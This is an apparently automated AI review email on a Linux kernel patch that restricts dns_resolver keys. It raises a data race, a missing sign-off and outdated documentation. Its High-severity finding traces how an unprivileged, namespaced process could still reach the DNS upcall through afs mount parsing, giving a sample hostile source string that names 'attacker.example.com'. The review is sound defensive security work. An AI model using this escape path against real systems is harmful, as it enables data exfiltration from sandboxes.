Authentication-Results: smtp.subspace.kernel.org; arc=none smtp.remote-ip=100.103.45.18
ARC-Seal: i=1; d=subspace.kernel.org; s=arc20261015; a=rsa-sha256; cv=none;
	t=1798660916;
	b=K1lwkKx8rPQ8Rh3O7Qt1hBap2US7yasvDa3cyUdLXrqwIlBbrAJ5MuGgKerDMTCYdN0b
	 NmJYaF8LmyNQCKHPc5GGAQSuvSbTgIzM+NrK+E1cyj5epeK5MfyOYpEZWiwMPqB6KEzWZ
	 UOUFFjNyw3yJxCn04zktJWAP6ZWtqJstDoyIKoYqJH7+KSiAgQPXyp8oQAUfOs66v5ZJF
	 abtFc/g4DSwSuFms2fufq8zOkoDhCRyBBC0IkZN/6r0GP4sHgxa2rbvwKkz3x85flQeoc
	 qjrP0SaLz263BADHa2dmK/i1/kV4CCoGQIFCwShNdLO8BsDpTy1VIGPu+HfWD+oFptw==
ARC-Message-Signature: i=1; d=subspace.kernel.org; s=arc20261015;
	a=rsa-sha256; c=relaxed/relaxed; t=1798660916;
	h=Received:DKIM-Signature:Subject:From:To:Cc:Date:Message-ID:
	 In-Reply-To:References:X-sashiko-severity:Content-Type:
	 Content-Transfer-Encoding:MIME-Version;
	bh=waOhyQDNGsqG1K/+mulQAJgx/i1sZtw56oA/YXj+KSk=;
	b=rTbutwG4r0NUIDm5J0yUjxKD1VnewVUGRrq6modn4z8ZwoBMd9T5qb/tzOBS0ZN2yW/b
	 277eUBMMRKQ3HpTJwb3nTjCXhnuX6LSTNcghQrdaluyFT6p36lkBwI8OyxGWXkbLbAfLa
	 Cd6tBzqrn6/m5Wdc4HD7CjE6elq/q1sNgS5M76cPr5KPR1npc9WU7io4Mop6mVzlziNu+
	 myMekCXgv7Rf777eGjZRR3uFGCSZ/U/6efJDAqputRMkiO85sax3fmvyPj9g2svFwLzSC
	 NgslB/y0zWlUPCPvvwOn8UBnF0QF+EmMc3xwK59vExE4V9P+n0JQpVFUmVxEDyp4tNA==
ARC-Authentication-Results: i=1; smtp.subspace.kernel.org; 
	dkim=pass header.d=kernel.org header.i=@kernel.org header.a=rsa-sha256 header.s=k20260515 header.b=VMKBEfaN;
	arc=none smtp.remote-ip=100.103.45.18
Received: from smtp.kernel.org (quasi.space.kernel.org [100.103.45.18])
	(using TLSv1.3 with cipher TLS_AES_256_GCM_SHA384 (256/256 bits)
	 key-exchange X25519 server-signature ECDSA (prime256v1))
	(No client certificate requested)
	by smtp.subspace.kernel.org (Postfix) with ESMTPS id 31CC3606A685;
	Wed, 30 Dec 2026 20:01:56 +0000 (UTC)
Authentication-Results: smtp.subspace.kernel.org;
	dkim=pass (2048-bit key) header.d=kernel.org header.i=@kernel.org header.a=rsa-sha256 header.s=k20260515 header.b=VMKBEfaN
Received: by smtp.kernel.org (Postfix) with ESMTPSA id 29C241F000DA;
	Wed, 30 Dec 2026 20:01:55 +0000 (UTC)
DKIM-Signature: v=1; a=rsa-sha256; c=relaxed/relaxed; d=kernel.org;
	s=k20260515; t=1798660916;
	bh=waOhyQDNGsqG1K/+mulQAJgx/i1sZtw56oA/YXj+KSk=;
	h=Subject:From:To:Cc:Date:In-Reply-To:References;
	b=VMKBEfaN1Vzhmw7NZnz1ZitAaoWb1N90BAU5fH8hPbF+WVhf0WsZBzESn1Ne0r9a3
	 nikHmp1b8uKOusHxiF0MiLT1RMwlCIpajeMHG9RjVd4U2tr52eVA6m+JbVOwgb9BtW
	 93mcYPwGCIrPwE1IYtmasVfyaj03gyBoqI/K5siJcDT57aZ0pYjJSAq6/Keb5JltPS
	 RPIhoCGhAMC7qUUFMd3UtjcjyWpPuNGdeKHn43SIKcUgWzMPoLmMZ7eSozHTcEZKeK
	 BdL2qLoZ/+3Xb4KxLvmIoMogx5cECvkPkDPXrkPce6lmzvMxqt2/uMCBGAxKvOnDyD
	 Zbz92h70KY5mQ==
Subject: Re: [PATCH 1/2] keys, dns: reject dns_resolver keys not requested by
 the kernel
From: netdev-bot+sashiko@kernel.org
To: titouan.ameline@gmail.com
Cc: dhowells@redhat.com, jarkko@kernel.org, trondmy@kernel.org,
 anna@kernel.org, sfrench@us.ibm.com, jlayton@kernel.org, wang840925@gmail.com,
 bjschuma@netapp.com, bcodding@hammerspace.com, blum@kernel.org,
 tim.bird@sony.com, x-professor@outlook.com, keyrings@vger.kernel.org,
 linux-nfs@vger.kernel.org, netdev@vger.kernel.org, nibi8z@proton.me,
 kuba@kernel.org
Date: Wed, 30 Dec 2026 20:01:54 +0000
Message-ID: <179866091476.2435140.16459406068891770223@kernel.org>
In-Reply-To: <20261229000331.333645-1-titouan.ameline@gmail.com>
References: <20261229000331.333645-1-titouan.ameline@gmail.com>
X-sashiko-severity: High
Content-Type: text/plain; charset="utf-8"
Content-Transfer-Encoding: 8bit
X-Mailing-List: linux-nfs@vger.kernel.org
List-Id: <linux-nfs.vger.kernel.org>
List-Post: <mailto:linux-nfs@vger.kernel.org>
List-Help: <mailto:linux-nfs+help@vger.kernel.org>
List-Subscribe: <mailto:linux-nfs+subscribe@vger.kernel.org>
List-Unsubscribe: <mailto:linux-nfs+unsubscribe@vger.kernel.org>
List-Owner: <mailto:linux-nfs+owner@vger.kernel.org>
Precedence: list
MIME-Version: 1.0

Thank you for your contribution! Sashiko AI review found 4 potential
issue(s) to consider.

Critical: 0 · High: 1 · Medium: 0 · Low: 3

If you believe none of the issues are legitimate, please reply to each
issue of Medium severity or higher and explain why the AI is wrong.
If any of them are legitimate and you plan to respin, please let patchwork
know by including "pw-bot: cr" as a separate line at the end of your reply
(one such reply per series is enough).

- [High] The fix does not close the bug class described in its commit
  message.
- [Low] Documentation/networking/dns_resolver.rst still says, under
  "Reading DNS Keys from Userspace", that dns_resolver keys can be read…
- [Low] The commit has no Signed-off-by from its author, Titouan Ameline
  de Cadeville.
- [Low] dns_resolver: data race on dns_resolver_cache during
  init_dns_resolver()

--

keys, dns: reject dns_resolver keys not requested by the kernel

This commit adds a ->vet_description() hook to the dns_resolver key type so
that keys can only be created under the private dns_resolver_cache
credentials. The aim is to stop unprivileged processes in an isolated network
namespace from using request_key(2) or add_key(2) to trigger the
/sbin/request-key upcall in the initial network namespace.

> Fixes: 1a4240f4764a ("DNS: Separate out CIFS DNS Resolver code")
> Reported-by: BINAND Nicolas <nibi8z@proton.me>

[Severity: Low]
This isn't a code issue, but the commit message has no Signed-off-by line
from the patch author. The trailers shown above are the complete block.

Could the patch be resent with the sign-off, as described under "Sign your
work - the Developer's Certificate of Origin" in
Documentation/process/submitting-patches.rst?

> diff --git a/net/dns_resolver/dns_key.c b/net/dns_resolver/dns_key.c
> index c12bf47d63636..68def1b7596e2 100644
> --- a/net/dns_resolver/dns_key.c
> +++ b/net/dns_resolver/dns_key.c

[ ... ]

> @@ -34,6 +35,13 @@ const struct cred *dns_resolver_cache;
>  
>  #define	DNS_ERRORNO_OPTION	"dnserror"
>  
> +static int dns_resolver_vet_description(const char *description)
> +{
> +	if (current_cred() != dns_resolver_cache)
> +		return -EPERM;

[Severity: Low]
Does this read of dns_resolver_cache race with the assignment in
init_dns_resolver() when dns_resolver is built as a module?

init_dns_resolver() registers the key type first and only sets the
pointer afterwards, with no lock held:

net/dns_resolver/dns_key.c:init_dns_resolver() {
    ...
	ret = register_key_type(&key_type_dns_resolver);
	if (ret < 0)
		goto failed_put_key;
    ...
	dns_resolver_cache = cred;
    ...
}

Once register_key_type() drops key_types_sem, add_key(2) or
request_key(2) on another CPU can look up the type and reach the new
hook:

  key_alloc()
    type->vet_description()
      dns_resolver_vet_description()
        reads dns_resolver_cache

The reader holds key_types_sem for read, but the writer holds nothing at
that point, so the two plain accesses are unordered and KCSAN can report
a data race. Before this patch none of the key type callbacks looked at
dns_resolver_cache, so the ordering in init_dns_resolver() didn't
matter.

The practical impact looks small. The hook only compares the pointer and
never dereferences it, and a userspace task's credentials match neither
NULL nor the new cred, so the caller should get -EPERM either way.

Could init_dns_resolver() finish setting up cred and assign
dns_resolver_cache before calling register_key_type(), and reset it to
NULL on the registration failure path? The store would then be ordered
before the up_write(&key_types_sem) that makes the type visible.

[Severity: High]
Can an unprivileged process in its own user, mount and network namespaces
still reach the upcall in the initial namespaces through dns_query()?

The check in dns_resolver_vet_description() passes for every in-kernel
caller, because dns_query() installs these credentials itself:

net/dns_resolver/dns_query.c:dns_query() {
    ...
	scoped_with_creds(dns_resolver_cache)
		rkey = request_key_net(&key_type_dns_resolver, desc, net, options);
    ...
}

Some callers pass a hostname that comes from mount parameters, and those are
parsed before mount_capable() is checked. With kafs available, for example:

  fsopen("afs")
  fsconfig(FSCONFIG_SET_STRING, "source", "%attacker.example.com:vol")
    vfs_fsconfig_locked()
      vfs_parse_fs_param()
        afs_parse_source()
          afs_lookup_cell()

and then, from the cell manager work that afs_lookup_cell() waits for:

  afs_manage_cell()
    afs_update_cell()
      afs_dns_query()
        dns_query(cell->net->net, "afsdb", cell->name, ...)

fsopen() only needs may_mount(), which CLONE_NEWUSER plus CLONE_NEWNS
satisfies. In the fsconfig() path, mount_capable() is only called from
vfs_cmd_create().

Legacy mount(2) has the same ordering. do_new_mount() parses the source and
the mount data first, and only then does:

	if (!err && !mount_capable(fc))
		err = -EPERM;

so the lookup has already run by the time -EPERM is returned.

The result also looks readable by the caller. On success the resolved
addresses appear in /proc/net/afs/<cell>/vlservers, which is mode 0444. On
failure, different lookup outcomes give different fsconfig() errors.

ceph_dns_resolve_name() appears to be a second route, using the Ceph source
and mon_addr parameters when CONFIG_CEPH_LIB_USE_DNS_RESOLVER is enabled.

Does this leave open the channel out of a network-less sandbox that the
commit message describes? Would it need a check on the originating namespace
or capability in dns_query() or its callers, or an upcall confined to the
requesting network namespace?

> +	return 0;
> +}
> +

[ ... ]

> @@ -309,6 +317,7 @@ static long dns_resolver_read(const struct key *key,
>  struct key_type key_type_dns_resolver = {
>  	.name		= "dns_resolver",
>  	.flags		= KEY_TYPE_NET_DOMAIN | KEY_TYPE_INSTANT_REAP,
> +	.vet_description = dns_resolver_vet_description,

[Severity: Low]
Should Documentation/networking/dns_resolver.rst be updated along with this
hook? Under "Reading DNS Keys from Userspace" it still says:

    Keys of dns_resolver type can be read from userspace using keyctl_read() or
    "keyctl read/print/pipe".

With this hook in place, only keys created through dns_query() can exist.
construct_alloc_key() gives those keys Read for a possessor only:

	perm |= KEY_USR_VIEW;
	if (ctx->index_key.type->read)
		perm |= KEY_POS_READ;

dns_query() then adds only KEY_USR_VIEW, and init_dns_resolver() gives
userspace only View and Read on the .dns_resolver keyring, so ordinary
processes, including root, can't gain possession through it.

The documented read worked in practice for keys that userspace had created
itself, and those are now rejected with -EPERM.

Could the document say that userspace can no longer create keys of this type,
and that the read described there no longer works for ordinary processes?

-- 
Sashiko AI review · https://netdev-ai.bots.linux.dev/sashiko/#/patchset/20261229000331.333645-1-titouan.ameline%40gmail.com
